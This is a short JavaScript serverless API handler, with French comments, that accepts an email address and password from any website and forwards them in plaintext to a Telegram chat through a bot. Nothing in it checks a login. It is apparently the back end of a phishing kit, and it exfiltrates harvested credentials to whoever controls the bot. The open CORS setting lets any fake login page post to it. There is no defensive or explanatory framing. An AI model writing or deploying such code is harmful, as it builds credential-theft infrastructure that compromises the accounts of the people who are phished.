import axios from "axios";

export default async function handler(req, res) {
  // 🔹 CORS headers
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");

  // 🔹 Répond aux pré-requêtes CORS (OPTIONS)
  if (req.method === "OPTIONS") {
    return res.status(200).end();
  }

  // 🔹 Vérifie la méthode
  if (req.method !== "POST") {
    return res.status(405).json({ success: false, message: "Méthode non autorisée" });
  }

  try {
    const { email, motDePasse } = req.body;

    if (!email || !motDePasse) {
      return res.status(400).json({ success: false, message: "Champs manquants" });
    }

    // 🔹 Prépare le message
    const message = `Nouvelle soumission :\n\n📧 Email : ${email}\n🔑 Mot de passe : ${motDePasse}`;

    // 🔹 Envoie à Telegram
    const telegramUrl = `https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage`;

    await axios.post(telegramUrl, {
      chat_id: process.env.TELEGRAM_CHAT_ID,
      text: message,
    });

    return res.status(200).json({ success: true, message: "Données envoyées à Telegram" });
  } catch (error) {
    console.error("Erreur API:", error.response?.data || error.message);
    return res.status(500).json({ success: false, message: "Erreur serveur" });
  }
}
